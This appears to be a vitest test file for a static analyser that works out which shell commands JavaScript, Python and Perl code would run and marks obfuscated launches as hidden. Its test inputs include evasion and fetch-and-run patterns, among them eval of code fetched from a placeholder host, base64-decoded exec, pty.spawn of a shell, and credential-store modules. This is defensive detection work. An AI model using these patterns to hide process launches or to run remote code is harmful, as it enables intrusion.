import { describe, expect, test } from 'vitest'
import { type Begun, begunByPython, begunByScript, linesOfReader } from '../src/code-starts.ts'
import { perlStartsNothing } from '../src/shows-perl.ts'

// Which programs code starts, as lines of sh. $UNSAID is what only the code knows, and what nobody can follow is hidden.

const CP = "import { exec, execFile, execFileSync, execSync, fork, spawn, spawnSync } from 'node:child_process'\n"
const SP = 'import os, shlex, subprocess, sys\n'

/** The lines that code starts, or that it hides something, or that nobody can read it. */
const told = (begun: Begun | null): string[] | 'hidden' | null =>
  begun === null ? null : begun.isHidden ? 'hidden' : begun.lines
const script = (code: string) => told(begunByScript(code))
const python = (code: string) => told(begunByPython(code))

describe('JavaScript', () => {
  test('code that starts nothing, also where a text or a comment says so', () => {
    for (const code of [
      'console.log(1)',
      "import { readFileSync } from 'node:fs'\nconsole.log(readFileSync('a.json', 'utf8'))",
      "import { concernsOf } from './src/policy.ts'\nfor (const line of ['git push', 'execSync(1)']) console.log(concernsOf(line))",
      `console.log("require('child_process').execSync('git push')")`,
      "// require('child_process').execSync('git push')\nconsole.log(/exec(.*)/.exec('a'))",
      "const names = ['child_process', 'fs']; console.log(names.includes('child_process'))",
      'class A { constructor(a) { this.a = a } }; console.log(new A(1).constructor.name, x instanceof Function)',
      "const db = { exec: (sql) => sql, spawn: 1 }; db.exec('SELECT 1'); console.log(db.spawn)",
      'await import(file)',
      "for (const k of ['window', 'document']) globalThis[k] = dom.window[k]",
    ])
      expect(script(code), code).toEqual([])
  })

  test('a program with its words, and a line for a shell', () => {
    expect(script(`${CP}execFileSync('git', ['log', '-3'])`)).toEqual(['git log -3'])
    expect(script(`${CP}execSync('git log -3 | head', { encoding: 'utf8' })`)).toEqual(['git log -3 | head'])
    expect(script(`${CP}spawnSync('git', ['show', \`\${rev}:a b.ts\`, name])`)).toEqual([
      `git show "$UNSAID"':a b.ts' "$UNSAID"`,
    ])
    expect(script(`${CP}execFileSync('git', ['log', ...more])`)).toEqual(['git log $UNSAID'])
    expect(script(`${CP}fork('./x.mjs')`)).toEqual(['node ./x.mjs'])
    expect(script(`${CP}execFileSync(process.execPath, ['y.mjs'])`)).toEqual(['node y.mjs'])
    // With a shell the words are one line for it.
    expect(script(`${CP}spawnSync('git log | head', { shell: true })`)).toContain('git log | head')
    expect(script(`${CP}const shell = true\nspawn('git', ['log', '; date'], { shell })`)).toContain('git log ; date')
  })

  test('in whatever way the code comes to the module that starts programs', () => {
    for (const code of [
      "require('child_process').execSync('git log')",
      "const { execSync } = require('node:child_process'); execSync('git log')",
      "const fs = require('fs'), { execSync: run } = require('child_process'); run('git log')",
      "const cp = require('child_process'); cp.execSync('git log')",
      "import * as cp from 'child_process'\ncp.execSync('git log')",
      "import cp, { spawn } from 'child_process'\ncp.execSync('git log')",
      "import { execSync as run } from 'child_process'\nrun('git log')",
      "const { execSync } = await import('node:child_process'); execSync('git log')",
      "(await import('child_process')).execSync('git log')",
      "import('child_process').then(({ execSync }) => execSync('git log'))",
      "import('child_process').then((cp) => cp.execSync('git log'))",
      "process.mainModule.require('child_process').execSync('git log')",
      "process.getBuiltinModule('child_process').execSync('git log')",
      // Code behind -e has it by its name.
      "child_process.execSync('git log')",
      `${CP}import { promisify } from 'node:util'\nconst run = promisify(exec)\nawait run('git log')`,
      "import cp from 'child_process'\nimport util from 'util'\nconst run = util.promisify(cp.execFile)\nawait run('git', ['log'])",
      "require('child_process')['execSync'] ; child_process.execSync('git log')",
    ])
      expect(['hidden', 'git log'], code).toContain(script(code)?.toString())
    expect(script("import cp from 'child_process'\ncp.execSync('git log')")).toEqual(['git log'])
  })

  test('a function of the code itself counts with what it gets', () => {
    expect(script(`${CP}const git = (...a) => execFileSync('git', a)\ngit('log', '-3'); git('status')`)).toEqual(
      expect.arrayContaining(['git log -3', 'git status']),
    )
    expect(script(`${CP}function sh(line) { return execSync(line).toString() }\nsh('git log'); sh('date')`)).toEqual([
      'git log',
      'date',
    ])
    expect(
      script(`${CP}const at = (rev, file) => execFileSync('git', ['show', rev + ':' + file])\nat('HEAD', 'a.ts')`),
    ).toEqual(['git show "$UNSAID":"$UNSAID"'])
    // One in another.
    expect(
      script(`${CP}const sh = (line) => execSync(line)\nconst log = (n) => sh('git log -' + n)\nlog(3)`)?.toString(),
    ).toContain('git log -')
    // Where nobody can tell what it gets.
    for (const code of [
      `${CP}const sh = (line) => execSync(line)\nlines.map(sh)`,
      `${CP}const sh = (line) => execSync(line)\nsh(lines[0])`,
      `${CP}const sh = (line) => execSync(line)\nx.sh = sh`,
    ])
      expect(script(code), code).toBe('hidden')
  })

  test('where it works and what it feeds a program counts as well', () => {
    expect(script(`${CP}execFileSync('git', ['log'], { cwd: '/srv/shop' })`)).toEqual(['cd /srv/shop && git log'])
    expect(script(`${CP}execFileSync('git', ['log'], { cwd })`)).toEqual(['cd "$UNSAID" && git log'])
    expect(script(`${CP}execFileSync('git', ['log'], options)`)).toEqual(['git log', 'cd "$UNSAID" && git log'])
    expect(script(`${CP}execFileSync('sh', { input: text })`)).toEqual(['cat "$UNSAID" | sh'])
    expect(script(`${CP}const p = spawn('sh'); p.stdin.write(text)`)).toEqual(['cat "$UNSAID" | sh'])
    expect(script(`${CP}process.stdin.pipe(process.stdout); execFileSync('sh')`)).toEqual(['sh'])
  })

  test('what nobody can follow is hidden', () => {
    for (const code of [
      `${CP}execSync(line)`,
      `${CP}execFileSync(program, ['log'])`,
      `${CP}['git log'].map(execSync)`,
      `${CP}const run = execSync; run('git log')`,
      `${CP}x.run = spawn`,
      "import * as cp from 'child_process'\ncp[name]('git log')",
      "import * as cp from 'child_process'\ncp.default.execSync('git log')",
      "import * as cp from 'child_process'\nkeep(cp)",
      "const { execSync } = child_process; execSync('git log')",
      "const load = require; load('child_process').execSync('git log')",
      "import { createRequire } from 'node:module'\ncreateRequire(import.meta.url)('child_process').execSync('git log')",
      "require('module')._load('child_process').execSync('git log')",
      "require('child_' + 'process').execSync('git log')",
      "require('child_' + rest).execSync('git log')",
      `import(\`node:\${name}\`).then((m) => m.execSync('git log'))`,
      "const m = 'child_process'; require(m).execSync('git log')",
      "globalThis['child_process'].execSync('git log')",
      "const cp = globalThis[name]; cp.execSync('git log')",
      "global.child_process.execSync('git log')",
      "process.binding('spawn_sync')",
      "process['bind' + 'ing']('spawn_sync')",
      "Bun.spawn(['git', 'log'])",
      "new Deno.Command('git', { args: ['log'] })",
      "import { $ } from 'zx'\nawait $`git log`",
      "import { execa } from 'execa'\nawait execa('git', ['log'])",
    ])
      expect(script(code), code).toBe('hidden')
  })

  test('code that it runs as a text is read like the rest, and one that stands nowhere may only come from a file', () => {
    expect(script(`eval("require('child_process').execSync('git log')")`)).toEqual(['git log'])
    expect(script(`new Function("require('child_process').execSync('git log')")()`)).toEqual(['git log'])
    expect(script(`(async () => {}).constructor("child_process.execSync('git log')")()`)).toEqual(['git log'])
    expect(
      script(`await import('data:text/javascript,' + encodeURIComponent("child_process.execSync('git log')"))`),
    ).toEqual(['git log'])
    const FS = "import { readFileSync } from 'node:fs'\n"
    expect(script(`${FS}new Function(readFileSync('a.js', 'utf8'))()`)).toEqual([])
    // Of a module of the project, or one of the texts that the code has, which count as code then.
    expect(script("import { text } from './a.js'\nnew Function(text)()")).toEqual([])
    expect(script("for (const s of ['a()', '<b>c</b>', 'b++']) new Function(s)()")).toEqual([])
    expect(script("for (const s of ['a()', `child_process.execSync('git log')`]) new Function(s)()")).toEqual([
      'git log',
    ])
    for (const code of [
      "const text = ['child_', 'process'].join(''); import('node:' + text); eval('import(' + x + ')')",
      "const text = '<b>' + 'process.binding(1)'; eval(text + '<')",
      'eval(atob(text))',
      "eval(Buffer.from(text, 'base64').toString())",
      'eval(String.fromCharCode(114, 101))',
      "eval(await (await fetch('https://a.example/x.js')).text())",
      `${FS}eval(readFileSync(0, 'utf8'))`,
      `${FS}eval(readFileSync('/dev/stdin', 'utf8'))`,
      'const run = eval; run(text)',
      'new Worker(text, { eval: true })',
      "await import('data:text/javascript;base64,' + text)",
    ])
      expect(script(code), code).toBe('hidden')
  })

  test('whether it may run a word that its line gives it is told', () => {
    for (const code of [
      'eval(process.argv[2])',
      'new Function(process.env.CODE)()',
      'const [, , a] = process.argv; eval(a)',
    ])
      expect(begunByScript(code), code).toMatchObject({ isHidden: false, runsWords: true })
    for (const code of ['console.log(process.argv[2])', "eval('1 + 1'); console.log(process.env.HOME)"])
      expect(begunByScript(code), code).toMatchObject({ isHidden: false, runsWords: false })
  })

  test('modules that talk to another computer by themselves are told', () => {
    expect(begunByScript("import { Client } from 'ssh2'\nnew Client()")?.reaches).toEqual(['ssh2'])
    expect(begunByScript("const { PrismaClient } = require('@prisma/client')")?.reaches).toEqual(['@prisma/client'])
    expect(begunByScript("import mysql from 'mysql2/promise'")?.reaches).toEqual(['mysql2/promise'])
    // Only what the package says of itself, and a file of the project.
    expect(begunByScript("require('pg/package.json').version; import('./pg/a.ts')")?.reaches).toEqual([])
    // So are those that give the passwords which the system keeps.
    expect(begunByScript("const keytar = require('keytar')")?.reaches).toEqual(['keytar'])
  })

  test('its names and texts are told, among which a variable may be that a program reads', () => {
    expect(begunByScript(`${CP}execFileSync('git', ['log'], { env: { GIT_PAGER: 'x' } })`)?.words).toContain(
      'GIT_PAGER',
    )
    expect(begunByScript("process.env['PAGER'] = 'x'")?.words).toContain('PAGER')
  })
})

describe('Python', () => {
  test('code that starts nothing, also where a text or a comment says so', () => {
    for (const code of [
      'print(1)',
      "import json, os\nprint(json.load(open('a.json')), os.path.exists('b'), os.environ.get('HOME'))",
      `print("import os; os.system('git push')")`,
      "# os.system('git push')\nprint(1)",
      "import re\nprint(re.compile('a').pattern, x.exec('b'))",
      'def system(x): return x\nprint(system(1))',
      "__import__('json').loads('1')",
    ])
      expect(python(code), code).toEqual([])
  })

  test('a program with its words, and a line for a shell', () => {
    expect(python(`${SP}subprocess.run(['git', 'log', '-3'], capture_output=True)`)).toEqual(['git log -3'])
    expect(python(`${SP}subprocess.check_output("git log | head", shell=True)`)).toEqual(['git log | head'])
    expect(python(`${SP}subprocess.run(["git", "show", f"{rev}:a.ts"])`)).toEqual(['git show "$UNSAID":a.ts'])
    expect(python(`${SP}subprocess.run('git log -3'.split())`)).toEqual(['git log -3'])
    expect(python(`${SP}subprocess.run(shlex.split('git log -3'))`)).toEqual(['git log -3'])
    expect(python(`${SP}subprocess.run(['git', 'log', *more])`)).toEqual(['git log $UNSAID'])
    expect(python(`${SP}subprocess.run([sys.executable, '-m', 'pytest'])`)).toEqual(['python3 -m pytest'])
    expect(python(`${SP}os.system('git log'); print(os.popen('date').read())`)).toEqual(
      expect.arrayContaining(['git log', 'date']),
    )
    expect(python(`${SP}cmd = ['git', 'log']\nsubprocess.run(cmd)`)).toEqual(['git log'])
  })

  test('in whatever way the code comes to a module that starts programs', () => {
    for (const code of [
      "import subprocess as sp\nsp.run(['git', 'log'])",
      "from subprocess import run, PIPE\nrun(['git', 'log'], stdout=PIPE)",
      "from subprocess import (\n  check_output as out,\n)\nout(['git', 'log'])",
      "from os import popen\npopen('git log')",
      "import os.path\nos.system('git log')",
      "import shutil\nshutil.os.system('git log')",
      "from shutil import os\nos.system('git log')",
      "if True: import os; os.system('git log')",
      `exec('import os; os.system("git log")')`,
      "import asyncio\nasyncio.run(asyncio.create_subprocess_shell('git log'))",
    ])
      expect(python(code), code).toEqual(['git log'])
  })

  test('a function of the code itself counts with what it gets', () => {
    expect(
      python(`${SP}def git(*a):\n    return subprocess.run(['git', *a], text=True)\ngit('log', '-3')\ngit('status')`),
    ).toEqual(['git log -3', 'git status'])
    expect(python(`${SP}sh = lambda line: subprocess.run(line, shell=True)\nsh('git log')`)).toEqual(['git log'])
    expect(python(`${SP}def sh(line, n=1): os.system(line)\nsh(n=2, line='git log')`)).toEqual(['git log'])
    for (const code of [
      `${SP}def sh(line): os.system(line)\nlist(map(sh, lines))`,
      `${SP}def sh(line): os.system(line)\nsh(lines[0])`,
    ])
      expect(python(code), code).toBe('hidden')
  })

  test('where it works and what it feeds a program counts as well', () => {
    expect(python(`${SP}subprocess.run(['git', 'log'], cwd='/srv/shop')`)).toEqual(['cd /srv/shop && git log'])
    expect(python(`${SP}subprocess.run(['git', 'log'], cwd=folder)`)).toEqual(['cd "$UNSAID" && git log'])
    expect(python(`${SP}os.chdir(folder)\nsubprocess.run(['git', 'log'])`)).toContain('cd "$UNSAID" && git log')
    expect(python(`${SP}subprocess.run(['sh'], input=text)`)).toEqual(['cat "$UNSAID" | sh'])
  })

  test('what nobody can follow is hidden', () => {
    for (const code of [
      `${SP}subprocess.run(cmd)`,
      `${SP}subprocess.run([program, 'log'])`,
      `${SP}run = subprocess.run\nrun(['git', 'log'])`,
      `${SP}getattr(os, 'system')('git log')`,
      `${SP}os.__dict__['system']('git log')`,
      `${SP}globals()['os'].system('git log')`,
      `${SP}os.execvp('git', ['git', 'log'])`,
      'from os import *\nsystem("git log")',
      "__import__('os').system('git log')",
      "__import__('o' + 's').system('git log')",
      "import importlib\nimportlib.import_module('subprocess').run(['git', 'log'])",
      "import sys\nsys.modules['os'].system('git log')",
      "print.__self__.__import__('os').system('git log')",
      "import pty\npty.spawn('sh')",
      "import ctypes\nctypes.CDLL(None).system(b'git log')",
      "import timeit\ntimeit.timeit('1')",
    ])
      expect(python(code), code).toBe('hidden')
  })

  test('code that it runs as a text may only come from a file where it stands nowhere', () => {
    expect(python("exec(open('a.py').read())")).toEqual([])
    expect(python('from a import text\nexec(text)')).toEqual([])
    expect(python(`for s in ['a()', 'import os; os.system("git log")']: exec(s)`)).toEqual(['git log'])
    expect(begunByPython('import sys\nexec(open(sys.argv[1]).read())')).toMatchObject({
      isHidden: false,
      runsWords: true,
    })
    expect(begunByPython('import sys\nprint(sys.argv[1])')).toMatchObject({ isHidden: false, runsWords: false })
    for (const code of [
      'exec(open(0).read())',
      "exec(open('/dev/stdin').read())",
      'import sys\nexec(sys.stdin.read())',
      "import base64\nexec(base64.b64decode('cHJpbnQ='))",
      "import urllib.request\nexec(urllib.request.urlopen('https://a.example/x').read())",
      "exec(''.join(chr(n) for n in numbers))",
    ])
      expect(python(code), code).toBe('hidden')
  })

  test('modules that talk to another computer by themselves are told', () => {
    expect(begunByPython('import paramiko')?.reaches).toEqual(['paramiko'])
    expect(begunByPython('from google.cloud import storage')?.reaches).toContain('google.cloud')
    expect(begunByPython('import psycopg2.extras as x')?.reaches).toEqual(['psycopg2.extras'])
    expect(begunByPython('from .docker import x\nimport my.github')?.reaches).toEqual([])
    // So are those that give the passwords which the system or a browser keeps.
    expect(begunByPython('import keyring, secretstorage')?.reaches).toEqual(['keyring', 'secretstorage'])
  })
})

describe('Perl', () => {
  test('code that only reads and shows starts nothing', () => {
    for (const code of [
      'print "$ARGV:$.: $_" if /order/',
      'while (/"([^"]+)"/g) { print "$1\n" }',
      'my $n = 0; $n++ while /a/g; END { print $n }',
      'do { print } if $. > 3',
      's/(\\w+)/<$1>/g; print',
      'print join(",", sort { $a <=> $b } @n), "\n"',
    ])
      expect(perlStartsNothing(code), code).toBe(true)
  })

  test('code with a word that may start something does not count as that', () => {
    for (const code of [
      "system 'git log'",
      "exec 'git', 'log'",
      'print `git log`',
      'print qx(git log)',
      "open F, 'git log |'",
      "open(F, '-|', 'git log')",
      'use strict',
      "require 'a.pl'",
      "eval 'sys' . 'tem(1)'",
      "&{'system'}('git log')",
      's/a/b/ee',
      'CORE::system(1)',
    ])
      expect(perlStartsNothing(code), code).toBe(false)
  })
})

test('the lines of code that only reads besides are told, and of any other none is enough', () => {
  const SP = 'import os, subprocess, sys\n'
  for (const [code, lines] of [
    [`${SP}print(subprocess.run(['docker', 'ps', '-a'], capture_output=True).stdout)`, ['docker ps -a']],
    [`${SP}os.system('df -h')\nprint(subprocess.getoutput('uptime | cut -c1-9'))`, ['df -h', 'uptime | cut -c1-9']],
    [`${SP}subprocess.run('ls', shell=True, executable='/bin/bash')`, ['ls']],
    ['import json\nprint(json.load(open("a")))', []],
    // What only the code knows is no word that anybody takes for one that only looks.
    [`${SP}for name in names: subprocess.run(['docker', name, 'web'])`, ['docker "$UNSAID" web']],
  ] as const)
    expect([code, linesOfReader(code)]).toEqual([code, lines])
  for (const code of [
    // It does more itself.
    `${SP}subprocess.run(['ls'])\nos.remove('a')`,
    `${SP}open('a', 'w').write(subprocess.getoutput('ls'))`,
    // The name of the program says not which one runs.
    `${SP}subprocess.run(['ls'], env={'PATH': '/tmp/x'})`,
    `${SP}subprocess.run(['ls'], executable='/tmp/go')`,
    `${SP}subprocess.run('ls', shell=True, executable='/tmp/go')`,
    `${SP}subprocess.run('ls', shell=True, executable=sys.argv[1])`,
    // The program is a word that it gets, or a list that nobody sees.
    `${SP}subprocess.run(['ls'], 0, '/tmp/go')`,
    `${SP}subprocess.run(['ls'], **options)`,
    `${SP}subprocess.run(sys.argv[1:])`,
    `${SP}subprocess.run(*given)`,
    `${SP}run = subprocess.run\nrun(['ls'])\ngetattr(subprocess, name)(['ls'])`,
  ])
    expect([code, linesOfReader(code)]).toEqual([code, null])
  expect(linesOfReader(`${SP}subprocess.run(['ls'], 0, None, timeout=2 ** 3)`)).toContain('ls')
  // In JavaScript too another shell than one that is known may get the line.
  for (const shell of [`'/bin/bash'`, 'true', `process.platform === 'win32'`])
    expect([shell, script(`${CP}execSync('ls', { shell: ${shell} })`)]).toEqual([shell, ['ls']])
  for (const shell of [`'/tmp/go'`, `process.argv[2] + 'x'`, 'SHELL', `a === b ? '/tmp/go' : 'sh'`])
    expect([shell, script(`${CP}execSync('ls', { shell: ${shell} })`)]).toEqual([shell, 'hidden'])
  expect(script(`${CP}const shell = '/tmp/go'\nexecSync('ls', { shell })`)).toBe('hidden')
})

test('too much to look at, too deep or too long is hidden or read once', { timeout: 20_000 }, () => {
  const many = `${CP}${"execFileSync('git', ['log'])\n".repeat(200)}`
  expect(script(many)).toBe('hidden')
  const deep = `${CP}const a = (x) => execSync(x)\nconst b = (x) => a(x)\nconst c = (x) => b(x)\nconst d = (x) => c(x)\nconst e = (x) => d(x)\ne('git log')`
  expect(['hidden', 'git log']).toContain(script(deep)?.toString())
  for (const piece of [
    "execSync('a');",
    'require(',
    'f(a => f(',
    'import(x);',
    'eval(',
    "eval('",
    'a = b;',
    "'child_process',",
  ]) {
    const code = CP + piece.repeat(Math.floor(60_000 / piece.length))
    const begun = begunByScript(code)
    expect(begun === null || Array.isArray(begun.lines)).toBe(true)
  }
  for (const piece of ["os.system('a');", 'import os\n', 'f = lambda a: f(a)\n', 'exec(', "exec('a')\n", 'a = b\n']) {
    const begun = begunByPython(SP + piece.repeat(Math.floor(60_000 / piece.length)))
    expect(begun === null || Array.isArray(begun.lines)).toBe(true)
  }
})
